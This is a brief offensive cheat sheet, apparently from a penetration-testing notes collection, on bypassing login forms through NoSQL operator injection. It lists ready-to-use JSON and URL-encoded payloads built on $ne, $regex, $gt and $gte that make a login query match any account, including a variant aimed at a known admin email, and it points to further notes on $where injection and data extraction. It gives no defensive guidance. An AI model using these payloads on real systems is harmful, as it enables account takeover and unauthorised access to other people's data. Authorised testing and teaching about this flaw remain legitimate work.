# NoSQL Auth Bypass (operator injection)

Login query with both fields user-controlled and unsanitised:

```javascript
db.users.find({email: "<email>", password: "<password>"})
```

Goal: make the query match any document, which logs us in as whoever it returns (usually the first user). Since `test:test` is known-invalid, a "not equal to junk" query matches every real account.

---

## Payloads

JSON body:

```javascript
{ "email": {"$ne": "x"},      "password": {"$ne": "x"} }
{ "email": {"$regex": ".*"},  "password": {"$regex": ".*"} }
```

URL-encoded form: in PHP, `param[$op]=val` is the same as `param: {$op: val}`.

```
email[$ne]=test@test.com&password[$ne]=test
email[$gt]=&password[$gt]=              # any string is greater than an empty string
email[$gte]=&password[$gte]=
email=admin@site.com&password[$ne]=x    # target a known account directly
```

Mix and match operators as needed. If none of these work, the backend may be using a `$where` JavaScript query instead, see `server-side-js.md`. The same operator tricks on a search field give in-band data extraction, see `data-extraction.md`.
